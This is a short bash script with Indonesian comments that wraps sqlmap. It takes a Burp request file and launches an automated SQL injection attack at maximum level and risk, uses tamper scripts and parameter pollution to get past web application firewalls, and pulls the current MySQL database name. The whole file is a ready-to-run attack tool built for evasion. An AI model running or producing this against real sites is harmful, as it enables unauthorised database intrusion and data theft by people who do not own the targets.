#!/bin/bash

# Banner keren
echo "======================================"
echo "      SQLMAP AUTO-WARRIOR v1.0       "
echo "======================================"

# Tanya nama file
read -p "Masukkan nama file request Burp (misal: req.txt): " FILE

if [ ! -f "$FILE" ]; then
    echo "[!] File tidak ditemukan bos!"
    exit 1
fi

# Jalankan SQLmap dengan settingan Expert Evasion
sqlmap -r "$FILE" --batch --random-agent --level 5 --risk 3 \
--tamper=space2comment,versionedmorekeywords,charliteral,between \
--hpp --threads 5 --dbms=mysql --current-db
